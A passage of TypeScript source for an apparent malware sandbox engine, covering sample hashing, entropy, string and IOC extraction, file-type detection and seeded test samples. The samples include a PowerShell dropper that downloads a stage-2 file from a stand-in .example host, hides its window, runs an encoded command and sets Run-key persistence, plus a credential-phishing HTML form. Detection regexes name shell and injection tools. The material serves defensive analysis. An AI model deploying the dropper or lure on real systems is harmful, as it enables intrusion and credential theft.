import crypto from 'node:crypto';
import path from 'node:path';
import zlib from 'node:zlib';
import { analyzeFileSecurity } from '../modules/fileSecurity.ts';
import {
  runHashLookup,
  runIpReputation,
  runUrlReputation,
  type AnalyzerResult,
} from './analyzers.ts';
import { datasetService } from './dataset.ts';
import { scanBufferWithYara, type YaraRuleMatch } from './yaraEngine.ts';

export type SandboxProfile =
  | 'windows-10-x64'
  | 'ubuntu-22-lts'
  | 'script-detonation'
  | 'static-triage';

export type SandboxVerdict = 'DANGEROUS' | 'SUSPICIOUS' | 'SAFE';
export type SandboxSeverity = 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';

export interface SandboxProcessEvent {
  pid: number;
  ppid: number;
  image: string;
  commandLine: string;
  integrity: 'System' | 'High' | 'Medium' | 'Low';
  outcome: 'Terminated' | 'Monitored' | 'Blocked';
  suspicious: boolean;
  evidenceId: string;
}

export interface SandboxFileOperation {
  action: 'READ' | 'WRITE' | 'DROP' | 'EXECUTE' | 'MODIFY';
  path: string;
  details: string;
  suspicious: boolean;
  evidenceId: string;
}

export interface SandboxRegistryOperation {
  action: 'QUERY' | 'SET_VALUE' | 'CREATE_KEY';
  key: string;
  value: string;
  suspicious: boolean;
  evidenceId: string;
}

export interface SandboxNetworkIndicator {
  indicator: string;
  kind: 'URL' | 'DOMAIN' | 'IP';
  protocol: string;
  verdict: 'malicious' | 'suspicious' | 'clean' | 'inconclusive';
  confidence: number;
  note: string;
  evidenceId: string;
}

export interface SandboxMitreTechnique {
  id: string;
  tactic: string;
  name: string;
  reason: string;
  evidenceId: string;
}

export interface SandboxEvidenceItem {
  id: string;
  tool: string;
  category: 'HASH' | 'YARA' | 'STATIC' | 'NETWORK' | 'SCRIPT' | 'BEHAVIOR' | 'EXTERNAL_REPORT';
  title: string;
  detail: string;
  severity: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW' | 'INFO';
  rawSnippet?: string;
}

export interface SandboxExtractedStrings {
  urls: string[];
  ips: string[];
  domains: string[];
  commands: string[];
  pathsAndRegistry: string[];
  printableSample: string[];
  totalExtracted: number;
}

export interface SandboxQuestionAnswer {
  question: string;
  answer: string;
  assessment: 'CONFIRMED' | 'SUSPECTED' | 'NOT_OBSERVED';
  evidenceIds: string[];
}

export interface ReportFormatProposalField {
  value: unknown;
  evidence: string[];
  confidence: 'high' | 'medium' | 'low';
  requires?: string[];
}

export interface ReportFormatProposal {
  v: number;
  fields: Record<string, ReportFormatProposalField>;
  declaration?: Record<string, unknown>;
  failed?: string;
  notes?: string[];
}

export interface AttachedSandboxReport {
  id: string;
  sampleId: string;
  filename: string;
  format: 'cape' | 'cuckoo' | 'anyrun' | 'generic-sandbox' | 'unread';
  taskId: string;
  targetSha256: string | null;
  hashMismatch: boolean;
  warning?: string;
  proposal?: ReportFormatProposal | null;
  uploadedAt: string;
  uploadedBy: string;
  signatureCount: number;
  signatures: Array<{ name: string; severity: string; description: string }>;
  processes: Array<{ pid: number; ppid: number; name: string; commandLine: string }>;
  networkHosts: string[];
  droppedFiles: string[];
}

export interface SandboxAgentRosterEntry {
  key: string;
  name: string;
  role: string;
  messageCount: number;
  toolCount: number;
  status: 'done' | 'warn' | 'idle';
}

export interface SandboxDiscussionEvent {
  id: string;
  round: 'Opening' | 'Round 1' | 'Synthesis';
  kind: 'message' | 'tool_call' | 'notice' | 'failure';
  agentKey: string;
  agentName: string;
  roleLabel: string;
  summary: string;
  claims: Array<{ text: string; evidenceIds: string[] }>;
  fullReport: string;
  confidence: number;
  timestamp: string;
  status?: 'ok' | 'failed';
}

export interface SandboxDebate {
  outcome: string;
  consensusVerdict: SandboxVerdict;
  rounds: Array<{
    round: number;
    title: string;
    mediatorReading: string;
    points: Array<{
      targetAgent: string;
      point: string;
      status: 'corroborated' | 'uncorroborated' | 'revised';
      evidenceIds: string[];
    }>;
  }>;
  agentReports: Array<{
    agentKey: string;
    agentName: string;
    confidence: number;
    summary: string;
    evidenceIds: string[];
  }>;
}

export interface SandboxYaraMatchWithSample extends YaraRuleMatch {
  matchedBy: Array<'strings' | 'sha256'>;
  sampleStrings: Array<{ identifier: string; offset: number | null }>;
  sampleMatchDetail: string;
}

export interface SandboxStaticImport {
  dll: string;
  function: string;
  risk: 'HIGH' | 'MEDIUM' | 'LOW';
  evidenceId?: string;
}

export interface SandboxKeyFinding {
  text: string;
  evidenceIds: string[];
  basis: 'Corroborated' | 'Static' | 'Dynamic' | 'Network';
  techniqueIds: string[];
}

export interface SandboxDefensiveRecommendation {
  category: 'edr_hunting' | 'firewall' | 'registry_hardening' | 'gpo' | 'patching' | 'user_awareness' | 'other';
  action: string;
  rationale: string;
  priority: 'P0' | 'P1' | 'P2';
  techniqueId?: string;
  detection?: string;
}

export interface SandboxPipelineStage {
  key: string;
  label: string;
  kind: 'analysis' | 'debate' | 'verdict' | 'report';
  ran: boolean;
  reason: string;
  agents: string[];
  durationMs: number;
}

export interface SandboxPESection {
  name: string;
  virtualAddress: string;
  virtualSize: number;
  rawSize: number;
  entropy: number;
  characteristics: string;
  suspicious: boolean;
}

export interface SandboxStaticExport {
  name: string;
  ordinal: number;
  rva: string;
}

export interface SandboxEmbeddedResource {
  type: string;
  location: string;
  size: number;
  entropy: number;
  sha256: string;
  carved: boolean;
}

export interface SandboxDecodedConfig {
  key: string;
  value: string;
  howObtained: string;
  evidenceIds: string[];
}

export interface SandboxCallMapFunction {
  address: string;
  offset: string;
  names: string[];
  read: boolean;
  listedIn: string[];
  calls: string[];
  calledBy: string[];
}

export interface SandboxCallMap {
  imageBase: string | null;
  roots: string[];
  functions: SandboxCallMapFunction[];
}

export interface SandboxSignatureEvent {
  name: string;
  description: string;
  severity: number;
  techniqueIds: string[];
  marks: string[];
  evidenceId: string;
}

export interface SandboxGeneratedRule {
  kind: 'yara' | 'sigma' | 'suricata' | 'snort';
  name: string;
  body: string;
  autoGenerated: boolean;
  matchesSample: boolean | null;
  matchDetail: string;
  sourceEvidence: string[];
  compileError: string | null;
}

export interface SandboxStixBundle {
  type: 'bundle';
  id: string;
  objects: Array<Record<string, unknown>>;
}

export interface RestMappingChannelResult {
  matched: number;
  kept: number;
  dropped: number;
  truncated: boolean;
  error?: string;
}

export interface RestMappingPreview {
  target_sha256: string | null;
  channels: Record<string, RestMappingChannelResult>;
}

export interface SandboxAnalysisRun {
  id: string;
  sampleId: string;
  profile: SandboxProfile;
  staticProvider: string;
  sandboxProvider: string;
  status: 'COMPLETED';
  startedAt: string;
  completedAt: string;
  durationMs: number;
  verdict: SandboxVerdict;
  riskScore: number;
  confidence: number;
  severity: SandboxSeverity;
  family: string;
  familyDescription: string;
  tactics: string[];
  executiveSummary: string;
  keyFindings: SandboxKeyFinding[];
  recommendations: SandboxDefensiveRecommendation[];
  pipelineStages: SandboxPipelineStage[];
  hashes: {
    md5: string;
    sha1: string;
    sha256: string;
    sha512: string;
  };
  entropy: {
    value: number;
    classification: 'Low / Plaintext' | 'Normal' | 'Elevated' | 'High / Packed or Encoded';
  };
  magicBytes: string;
  architecture: string | null;
  packerHint: string | null;
  staticImports: SandboxStaticImport[];
  staticSections: SandboxPESection[];
  staticExports: SandboxStaticExport[];
  embeddedResources: SandboxEmbeddedResource[];
  apiCapabilities: Record<string, number>;
  decodedConfig: SandboxDecodedConfig[];
  callMap: SandboxCallMap;
  yaraMatches: SandboxYaraMatchWithSample[];
  hashLookups: Array<{
    algorithm: 'MD5' | 'SHA1' | 'SHA256';
    hash: string;
    verdict: AnalyzerResult['verdict'];
    confidence: number;
    note: string;
    source: string;
  }>;
  extractedStrings: SandboxExtractedStrings;
  hexPreview: string[];
  processes: SandboxProcessEvent[];
  fileOperations: SandboxFileOperation[];
  registryOperations: SandboxRegistryOperation[];
  sandboxSignatures: SandboxSignatureEvent[];
  networkIndicators: SandboxNetworkIndicator[];
  mitreTechniques: SandboxMitreTechnique[];
  generatedRules: SandboxGeneratedRule[];
  stixBundle: SandboxStixBundle;
  evidenceLedger: SandboxEvidenceItem[];
  qaResults: SandboxQuestionAnswer[];
  agentRoster: SandboxAgentRosterEntry[];
  discussionEvents: SandboxDiscussionEvent[];
  debate: SandboxDebate;
  attachedReportSummary: {
    reportId: string;
    filename: string;
    format: string;
    taskId: string;
    hashMismatch: boolean;
    targetSha256: string | null;
    signatureCount: number;
  } | null;
}

export interface SandboxSampleRecord {
  id: string;
  filename: string;
  sha256: string;
  sha512: string;
  sha1: string;
  md5: string;
  sizeBytes: number;
  mimeType: string;
  magicType: string;
  magicBytes: string;
  architecture: string | null;
  extension: string;
  extensionMismatch: boolean;
  doubleExtension: boolean;
  entropy: number;
  isSeeded: boolean;
  uploadedAt: string;
  uploadedBy: string;
  buffer: Buffer;
  attachedReports: AttachedSandboxReport[];
  rawReportObjects: Map<string, Record<string, any>>;
  runs: SandboxAnalysisRun[];
}

export interface SandboxSampleSummary {
  id: string;
  filename: string;
  sha256: string;
  sha512: string;
  sha1: string;
  md5: string;
  sizeBytes: number;
  mimeType: string;
  magicType: string;
  magicBytes: string;
  architecture: string | null;
  extension: string;
  extensionMismatch: boolean;
  doubleExtension: boolean;
  entropy: number;
  isSeeded: boolean;
  uploadedAt: string;
  uploadedBy: string;
  runsCount: number;
  attachedReportsCount: number;
  latestRun: {
    id: string;
    profile: SandboxProfile;
    verdict: SandboxVerdict;
    riskScore: number;
    severity: SandboxSeverity;
    family: string;
    completedAt: string;
    yaraCount: number;
    mitreCount: number;
  } | null;
}

export interface SandboxSampleDetail extends SandboxSampleSummary {
  attachedReports: AttachedSandboxReport[];
  runs: SandboxAnalysisRun[];
}

const MAX_UPLOAD_BYTES = 15 * 1024 * 1024;
const MAX_REPORT_BYTES = 2 * 1024 * 1024;

export const SANDBOX_PROFILES: Array<{
  id: SandboxProfile;
  label: string;
  description: string;
}> = [
  {
    id: 'windows-10-x64',
    label: 'Windows 10 x64 Sandbox',
    description: 'PE headers, PowerShell/WSH staging, registry persistence, and outbound network trace.',
  },
  {
    id: 'ubuntu-22-lts',
    label: 'Ubuntu 22.04 LTS Sandbox',
    description: 'ELF headers, shell/curl/wget staging, temporary file drops, and socket IOCs.',
  },
  {
    id: 'script-detonation',
    label: 'Script & HTML Detonation',
    description: 'De-obfuscation of Base64/atob blocks, embedded URLs, and DOM credential-form lures.',
  },
  {
    id: 'static-triage',
    label: 'Static Triage Only',
    description: 'Cryptographic hashes, YARA rules, entropy, string extraction, and corpus IOC lookups.',
  },
];

function sanitizeFilename(raw: string | undefined | null): string {
  const base = path.basename(String(raw || 'sample.bin')).trim() || 'sample.bin';
  const cleaned = base.replace(/[^A-Za-z0-9._-]/g, '_').slice(0, 180);
  return cleaned || 'sample.bin';
}

function computeEntropy(buf: Buffer): number {
  if (!buf.length) return 0;
  const counts = new Uint32Array(256);
  for (let i = 0; i < buf.length; i++) {
    counts[buf[i]] += 1;
  }
  let entropy = 0;
  const len = buf.length;
  for (let i = 0; i < 256; i++) {
    const c = counts[i];
    if (!c) continue;
    const p = c / len;
    entropy -= p * Math.log2(p);
  }
  return Number(entropy.toFixed(2));
}

function classifyEntropy(val: number): SandboxAnalysisRun['entropy']['classification'] {
  if (val >= 7.1) return 'High / Packed or Encoded';
  if (val >= 5.5) return 'Elevated';
  if (val >= 3.2) return 'Normal';
  return 'Low / Plaintext';
}

function buildHexPreview(buf: Buffer, maxBytes = 256): string[] {
  const slice = buf.subarray(0, maxBytes);
  const lines: string[] = [];
  for (let offset = 0; offset < slice.length; offset += 16) {
    const chunk = slice.subarray(offset, offset + 16);
    const hexParts: string[] = [];
    let ascii = '';
    for (let i = 0; i < 16; i++) {
      if (i < chunk.length) {
        const b = chunk[i];
        hexParts.push(b.toString(16).padStart(2, '0'));
        ascii += b >= 0x20 && b <= 0x7e ? String.fromCharCode(b) : '.';
      } else {
        hexParts.push('  ');
        ascii += ' ';
      }
    }
    const addr = offset.toString(16).padStart(8, '0');
    lines.push(`${addr}  ${hexParts.slice(0, 8).join(' ')}  ${hexParts.slice(8).join(' ')}  |${ascii}|`);
  }
  return lines;
}

const BENIGN_METADATA_DOMAINS = new Set([
  'www.w3.org',
  'w3.org',
  'schemas.openxmlformats.org',
  'schemas.microsoft.com',
  'purl.org',
  'ns.adobe.com',
  'xmlns.com',
  'example.com',
  'www.example.com',
  'localhost',
]);

function isPrivateOrLoopbackIp(ip: string): boolean {
  const parts = ip.split('.').map(Number);
  if (parts.length !== 4 || parts.some((n) => !Number.isInteger(n) || n < 0 || n > 255)) {
    return true;
  }
  const [a, b] = parts;
  if (a === 0 || a === 10 || a === 127) return true;
  if (a === 172 && b >= 16 && b <= 31) return true;
  if (a === 192 && b === 168) return true;
  if (a === 169 && b === 254) return true;
  return false;
}

function extractStringsAndIndicators(buf: Buffer): SandboxExtractedStrings {
  const asciiMatches = buf.toString('latin1').match(/[\x20-\x7e]{5,}/g) || [];
  const utf16Text = buf.length >= 2 ? buf.toString('utf16le') : '';
  const utf16Matches = utf16Text.match(/[\x20-\x7e]{6,}/g) || [];

  const seenStrings = new Set<string>();
  const allStrings: string[] = [];
  for (const raw of [...asciiMatches, ...utf16Matches]) {
    const cleaned = raw.trim();
    if (cleaned.length < 5 || seenStrings.has(cleaned)) continue;
    seenStrings.add(cleaned);
    allStrings.push(cleaned);
    if (allStrings.length >= 300) break;
  }

  const combinedText = [
    buf.toString('utf-8'),
    ...allStrings,
  ].join('\n');

  const urlRegex = /\bhttps?:\/\/[A-Za-z0-9\-._~:/?#[\]@!$&'()*+,;=%]+/gi;
  const ipRegex = /\b(?:(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\.){3}(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\b/g;
  const domainRegex = /\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|org|io|co|info|biz|ru|cn|tk|top|xyz|pw|cc|example|local)\b/gi;

  const urls = Array.from(
    new Set((combinedText.match(urlRegex) || []).map((u) => u.replace(/[)"'<>.,;]+$/, '')))
  )
    .filter((u) => {
      try {
        return !BENIGN_METADATA_DOMAINS.has(new URL(u).hostname.toLowerCase());
      } catch {
        return false;
      }
    })
    .slice(0, 20);

  const ips = Array.from(new Set(combinedText.match(ipRegex) || []))
    .filter((ip) => !isPrivateOrLoopbackIp(ip))
    .slice(0, 20);

  const urlHosts = new Set(
    urls
      .map((u) => {
        try {
          return new URL(u).hostname.toLowerCase();
        } catch {
          return '';
        }
      })
      .filter(Boolean)
  );

  const domains = Array.from(
    new Set((combinedText.match(domainRegex) || []).map((d) => d.toLowerCase()))
  )
    .filter((d) => !d.endsWith('.exe') && !d.endsWith('.dll') && !d.endsWith('.ps1'))
    .filter((d) => !urlHosts.has(d) && !BENIGN_METADATA_DOMAINS.has(d))
    .slice(0, 20);

  const commandRe =
    /(?:powershell|cmd\.exe|wscript|cscript|mshta|certutil|bitsadmin|regsvr32|rundll32|curl\s+|wget\s+|invoke-expression|frombase64string|createobject|wscript\.shell|autoopen|document_open|atob\(|<form|type=["']password["']|chmod\s+\+x|\/bin\/sh|bash\s+-c|VirtualAllocEx|WriteProcessMemory|CreateRemoteThread|NtUnmapViewOfSection|URLDownloadToFile|IsDebuggerPresent|WinExec|RegSetValueEx|GetAsyncKeyState|SetWindowsHookEx|SmtpClient)/i;
  const pathRegRe =
    /(?:HKCU\\|HKLM\\|Software\\Microsoft\\Windows\\CurrentVersion\\Run|%TEMP%|%APPDATA%|C:\\Users\\|\/tmp\/|\/etc\/cron|\/dev\/tcp\/)/i;

  const commands = allStrings.filter((s) => commandRe.test(s)).slice(0, 25);
  const pathsAndRegistry = allStrings.filter((s) => pathRegRe.test(s)).slice(0, 20);

  return {
    urls,
    ips,
    domains,
    commands,
    pathsAndRegistry,
    printableSample: allStrings.slice(0, 60),
    totalExtracted: allStrings.length,
  };
}

function detectMagicSummary(buf: Buffer, filename: string, mimeInput = ''): {
  magicType: string;
  mimeType: string;
  extension: string;
  architecture: string | null;
} {
  const ext = path.extname(filename).toLowerCase();
  if (buf.length >= 2 && buf[0] === 0x4d && buf[1] === 0x5a) {
    return {
      magicType: ext === '.dll' ? 'Windows PE Library (DLL)' : 'Windows PE Executable (MZ)',
      mimeType: mimeInput || 'application/x-dosexec',
      extension: ext,
      architecture: buf.length > 0x40 ? 'x86/x64' : null,
    };
  }
  if (buf.length >= 4 && buf[0] === 0x7f && buf[1] === 0x45 && buf[2] === 0x4c && buf[3] === 0x46) {
    return {
      magicType: ext === '.so' ? 'Linux ELF Shared Object' : 'Linux ELF Binary',
      mimeType: mimeInput || 'application/x-executable',
      extension: ext,
      architecture: buf[4] === 2 ? 'x86-64' : 'x86',
    };
  }
  if (
    buf.length >= 4 &&
    ((buf[0] === 0xcf && buf[1] === 0xfa && buf[2] === 0xed && buf[3] === 0xfe) ||
      (buf[0] === 0xce && buf[1] === 0xfa && buf[2] === 0xed && buf[3] === 0xfe))
  ) {
    return {
      magicType: 'macOS Mach-O Binary',
      mimeType: mimeInput || 'application/x-mach-binary',
      extension: ext,
      architecture: buf[0] === 0xcf ? 'arm64/x86-64' : 'x86',
    };
  }
  if (buf.subarray(0, 5).toString('ascii') === '%PDF-') {
    return { magicType: 'PDF Document', mimeType: 'application/pdf', extension: ext, architecture: null };
  }
  if (buf.length >= 4 && buf[0] === 0x50 && buf[1] === 0x4b && buf[2] === 0x03 && buf[3] === 0x04) {
    if (ext === '.apk') {
      return { magicType: 'Android Package (APK)', mimeType: 'application/vnd.android.package-archive', extension: ext, architecture: null };
    }
    if (ext === '.jar') {
      return { magicType: 'Java Archive (JAR)', mimeType: 'application/java-archive', extension: ext, architecture: null };
    }
    const officeZip = ['.docx', '.xlsx', '.pptx', '.xlsm', '.docm'].includes(ext);
    return {
      magicType: officeZip ? 'OpenXML Office Container (ZIP)' : 'ZIP Archive',
      mimeType: officeZip ? 'application/vnd.openxmlformats-officedocument' : 'application/zip',
      extension: ext,
      architecture: null,
    };
  }
  if (buf.length >= 8 && buf[0] === 0x89 && buf[1] === 0x50 && buf[2] === 0x4e && buf[3] === 0x47) {
    return { magicType: 'PNG Image', mimeType: 'image/png', extension: ext || '.png', architecture: null };
  }
  if (buf.length >= 3 && buf[0] === 0xff && buf[1] === 0xd8 && buf[2] === 0xff) {
    return { magicType: 'JPEG Image', mimeType: 'image/jpeg', extension: ext || '.jpg', architecture: null };
  }
  if (buf.subarray(0, 4).toString('ascii') === 'GIF8') {
    return { magicType: 'GIF Image', mimeType: 'image/gif', extension: ext || '.gif', architecture: null };
  }
  if (buf.subarray(0, 8).equals(Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]))) {
    const isMsi = ext === '.msi';
    return {
      magicType: isMsi ? 'Windows Installer (MSI)' : 'Microsoft OLE2 Compound Document',
      mimeType: isMsi ? 'application/x-msi' : 'application/vnd.ms-office',
      extension: ext,
      architecture: null,
    };
  }
  if (buf.length >= 2 && buf[0] === 0x1f && buf[1] === 0x8b) {
    return { magicType: 'GZIP Compressed Archive', mimeType: 'application/gzip', extension: ext || '.gz', architecture: null };
  }
  const preview = buf.toString('utf-8', 0, 1024);
  // Reports often mention PowerShell by name. Require script syntax for content-based detection.
  const hasPowerShellSyntax =
    /^\s*(?:#![^\r\n]*\bpwsh\b|(?:powershell|pwsh)(?:\.exe)?\s+-[a-z]|invoke-expression\s+[$('"@]|\$\w+\s*=\s*\[convert\]::frombase64string\s*\()/im.test(preview);
  if (ext === '.ps1' || hasPowerShellSyntax) {
    return { magicType: 'PowerShell Script', mimeType: 'text/x-powershell', extension: ext || '.ps1', architecture: null };
  }
  if (ext === '.html' || ext === '.htm' || /<!doctype html|<html\b|<form\b/i.test(preview)) {
    return { magicType: 'HTML Document / Web Lure', mimeType: 'text/html', extension: ext || '.html', architecture: null };
  }
  if (['.js', '.vbs', '.bat', '.cmd', '.sh', '.hta', '.py'].includes(ext)) {
    return { magicType: 'Executable Script', mimeType: mimeInput || 'text/plain', extension: ext, architecture: null };
  }
  if (/X5O!P%@AP\[4\\PZX54/.test(buf.toString('latin1', 0, 128))) {
    return { magicType: 'EICAR Antivirus Test Payload', mimeType: 'application/x-eicar-test', extension: ext || '.com', architecture: null };
  }
  return {
    magicType: ['.txt', '.log', '.json', '.md', '.csv', '.xml', '.yaml', '.yml', '.svg'].includes(ext)
      ? 'Plaintext / Structured Document'
      : 'Generic Binary / Text',
    mimeType: mimeInput || (ext === '.txt' ? 'text/plain' : 'application/octet-stream'),
    extension: ext,
    architecture: null,
  };
}

class SandboxEngine {
  private samples = new Map<string, SandboxSampleRecord>();
  private readyPromise: Promise<void>;

  constructor() {
    this.readyPromise = this.seedDefaults();
  }

  public async ensureReady(): Promise<void> {
    await this.readyPromise;
  }

  private async seedDefaults(): Promise<void> {
    const seededPayloads: Array<{
      id: string;
      filename: string;
      content: string | Buffer;
      uploadedAt: string;
      profile: SandboxProfile;
    }> = [
      {
        id: 'smp_seed_agenttesla',
        filename: '7d9c4b1e_agenttesla_wireshark_key.exe',
        content: Buffer.concat([
          Buffer.from('MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00PE\x00\x00', 'latin1'),
          Buffer.from(
            [
              'AgentTesla_v3_Stub',
              'Imports: VirtualAllocEx WriteProcessMemory CreateRemoteThread GetAsyncKeyState',
              'SmtpClient exfil target: https://meridian-payroll-update.example/smtp-gate',
              'C2 Socket: 203.0.113.77',
              'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WiresharkKeySync',
            ].join('\n'),
            'utf-8'
          ),
        ]),
        uploadedAt: '2026-10-15T14:43:00.000Z',
        profile: 'windows-10-x64',
      },
      {
        id: 'smp_seed_eicar',
        filename: 'eicar_test_payload.com',
        content: 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
        uploadedAt: '2026-10-15T09:15:00.000Z',
        profile: 'windows-10-x64',
      },
      {
        id: 'smp_seed_ps1',
        filename: 'dropper_stage1.ps1',
        content: [
          '# Stage-1 PowerShell loader artifact captured in quarantine',
          '$ErrorActionPreference = "SilentlyContinue"',
          '$payload = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("aHR0cHM6Ly9tZXJpZGlhbi1wYXlyb2xsLXVwZGF0ZS5leGFtcGxlL3N0YWdlMg=="))',
          'Start-Process powershell.exe -ArgumentList "-WindowStyle Hidden -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0AA=="',
          'Invoke-WebRequest -Uri "https://meridian-payroll-update.example/stage2.bin" -OutFile "$env:TEMP\\updater_cache.exe"',
          '$c2 = "203.0.113.77"',
          'Set-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name "MeridianSync" -Value "$env:TEMP\\updater_cache.exe"',
          'Invoke-Expression $payload',
        ].join('\n'),
        uploadedAt: '2026-10-15T11:30:00.000Z',
        profile: 'windows-10-x64',
      },
      {
        id: 'smp_seed_html',
        filename: 'Invoice_Q3_meridian.html',
        content: [
          '<!DOCTYPE html>',
          '<html><head><title>Action Required: Payroll Update</title></head>',
          '<body>',
          '  <h3>Urgent Payroll Verification Required</h3>',
          '  <p>Verify your account immediately to avoid suspension of October disbursement.</p>',
          '  <form action="https://meridian-sso-verify.example/login" method="POST">',
          '    <input type="email" name="email" placeholder="Corporate Email" />',
          '    <input type="password" name="password" placeholder="SSO Password" />',
          '    <button type="submit">Continue</button>',
          '  </form>',
          '  <script>',
          '    const decoded = atob("aHR0cHM6Ly9tZXJpZGlhbi1wYXlyb2xsLXVwZGF0ZS5leGFtcGxlL3Nzbz8=");',
          '    console.log("Telemetry endpoint:", decoded);',
          '  </script>',
          '</body></html>',
        ].join('\n'),
        uploadedAt: '2026-10-14T16:40:00.000Z',
        profile: 'script-detonation',
      },
      {
        id: 'smp_seed_clean',
        filename: 'quarterly_security_summary.txt',
        content: [
          'Meridian Internal Security Summary - Q4 2026',
          '1. Phishing simulation completion rate reached 96.4%.',
          '2. Zero unauthorized changes detected in production SSO policies.',
          '3. Contact security-desk@meridian.example for incident escalation.',
        ].join('\n'),
        uploadedAt: '2026-10-13T10:05:00.000Z',
        profile: 'static-triage',
      },
    ];

    const seedTasks: Promise<unknown>[] = [];
    for (const item of seededPayloads) {
      const buf = Buffer.isBuffer(item.content) ? item.content : Buffer.from(item.content, 'utf-8');
      const record = this.buildSampleRecord({
        id: item.id,
        filename: item.filename,
        buffer: buf,
        uploadedBy: 'CERT Sandbox Vault',
        uploadedAt: item.uploadedAt,
        isSeeded: true,
      });
      this.samples.set(record.id, record);
      seedTasks.push(
        this.runAnalysis(record.id, { profile: item.profile, skipExternalLookups: true }).catch(() => null)
      );
    }
    await Promise.all(seedTasks);
  }

  private buildSampleRecord(params: {
    id?: string;
    filename: string;
    buffer: Buffer;
    mimeInput?: string;
    uploadedBy: string;
    uploadedAt?: string;
    isSeeded: boolean;
  }): SandboxSampleRecord {
    const filename = sanitizeFilename(params.filename);
    const sha256 = crypto.createHash('sha256').update(params.buffer).digest('hex');
    const sha512 = crypto.createHash('sha512').update(params.buffer).digest('hex');
    const sha1 = crypto.createHash('sha1').update(params.buffer).digest('hex');
    const md5 = crypto.createHash('md5').update(params.buffer).digest('hex');
    const magicBytes = params.buffer.subarray(0, Math.min(16, params.buffer.length)).toString('hex');
    const magic = detectMagicSummary(params.buffer, filename, params.mimeInput);
    const parts = filename.split('.');
    const doubleExtension = parts.length >= 3 && /\.(pdf|doc|docx|xls|xlsx|txt|png|jpg)$/i.test(`.${parts[parts.length - 2]}`);
    const extensionMismatch =
      (magic.magicType.includes('Windows PE') && !['.exe', '.dll', '.scr', '.sys', '.ocx'].includes(magic.extension)) ||
      (magic.magicType.includes('PDF') && magic.extension !== '.pdf' && magic.extension !== '');

    return {
      id: params.id || `smp_${crypto.randomBytes(6).toString('hex')}`,
      filename,
      sha256,
      sha512,
      sha1,
      md5,
      sizeBytes: params.buffer.length,
      mimeType: magic.mimeType,
      magicType: magic.magicType,
      magicBytes,
      architecture: magic.architecture,
      extension: magic.extension || 'none',
      extensionMismatch,
      doubleExtension,
      entropy: computeEntropy(params.buffer),
      isSeeded: params.isSeeded,
      uploadedAt: params.uploadedAt || new Date().toISOString(),
      uploadedBy: params.uploadedBy,
      buffer: params.buffer,
      attachedReports: [],
      rawReportObjects: new Map(),
      runs: [],
    };
  }

  public summarizeSample(sample: SandboxSampleRecord): SandboxSampleSummary {
    const latest = sample.runs[0] || null;
    return {
      id: sample.id,
      filename: sample.filename,
      sha256: sample.sha256,
      sha512: sample.sha512,
      sha1: sample.sha1,
      md5: sample.md5,
      sizeBytes: sample.sizeBytes,
      mimeType: sample.mimeType,
      magicType: sample.magicType,
      magicBytes: sample.magicBytes,
      architecture: sample.architecture,
      extension: sample.extension,
      extensionMismatch: sample.extensionMismatch,
      doubleExtension: sample.doubleExtension,
      entropy: sample.entropy,
      isSeeded: sample.isSeeded,
      uploadedAt: sample.uploadedAt,
      uploadedBy: sample.uploadedBy,
      runsCount: sample.runs.length,
      attachedReportsCount: sample.attachedReports.length,
      latestRun: latest
        ? {
            id: latest.id,
            profile: latest.profile,
            verdict: latest.verdict,
            riskScore: latest.riskScore,
            severity: latest.severity,
            family: latest.family,
            completedAt: latest.completedAt,
            yaraCount: latest.yaraMatches.length,
            mitreCount: latest.mitreTechniques.length,
          }
        : null,
    };
  }

  public listSamples(): SandboxSampleSummary[] {
    return Array.from(this.samples.values())
      .sort((a, b) => new Date(b.uploadedAt).getTime() - new Date(a.uploadedAt).getTime())
      .map((s) => this.summarizeSample(s));
  }

  public getSampleDetail(id: string): SandboxSampleDetail | null {
    const sample = this.samples.get(id);
    if (!sample) return null;
    return {
      ...this.summarizeSample(sample),
      attachedReports: sample.attachedReports,
      runs: sample.runs,
    };
  }

  public uploadSample(params: {
    filename: string;
    buffer: Buffer;
    mimeType?: string;
    uploadedBy: string;
  }): { sample: SandboxSampleDetail; deduplicated: boolean } {
    if (!params.buffer || params.buffer.length === 0) {
      throw new Error('Uploaded sample is empty.');
    }
    if (params.buffer.length > MAX_UPLOAD_BYTES) {
      throw new Error(`Sample exceeds the ${MAX_UPLOAD_BYTES} byte sandbox limit.`);
    }

    const sha256 = crypto.createHash('sha256').update(params.buffer).digest('hex');
    for (const existing of this.samples.values()) {
      if (existing.sha256 === sha256) {
        return {
          sample: this.getSampleDetail(existing.id)!,
          deduplicated: true,
        };
      }
    }

    const record = this.buildSampleRecord({
      filename: params.filename,
      buffer: params.buffer,
      mimeInput: params.mimeType,
      uploadedBy: params.uploadedBy,
      isSeeded: false,
    });
    this.samples.set(record.id, record);
    return {
      sample: this.getSampleDetail(record.id)!,
      deduplicated: false,
    };
  }

  public deleteSample(id: string): boolean {
    const sample = this.samples.get(id);
    if (!sample) return false;
    return this.samples.delete(id);
  }

  private readByPath(obj: unknown, dotPath: string): unknown {
    if (!dotPath || typeof obj !== 'object' || obj === null) return undefined;
    const parts = dotPath.split('.').filter(Boolean);
    let cur: any = obj;
    for (const p of parts) {
      if (cur === null || typeof cur !== 'object') return undefined;
      cur = cur[p];
    }
    return cur;
  }

  private buildReportFormatProposal(parsed: Record<string, any>, filename: string): ReportFormatProposal {
    const topKeys = Object.keys(parsed);
    const fields: Record<string, ReportFormatProposalField> = {};

    const arrayKeyFor = (candidates: string[]) =>
      candidates.find((k) => Array.isArray(parsed[k])) ||
      topKeys.find((k) => Array.isArray(parsed[k]) && candidates.some((c) => k.toLowerCase().includes(c)));

    const sigKey = arrayKeyFor(['detections', 'alerts', 'findings', 'rules', 'events']);
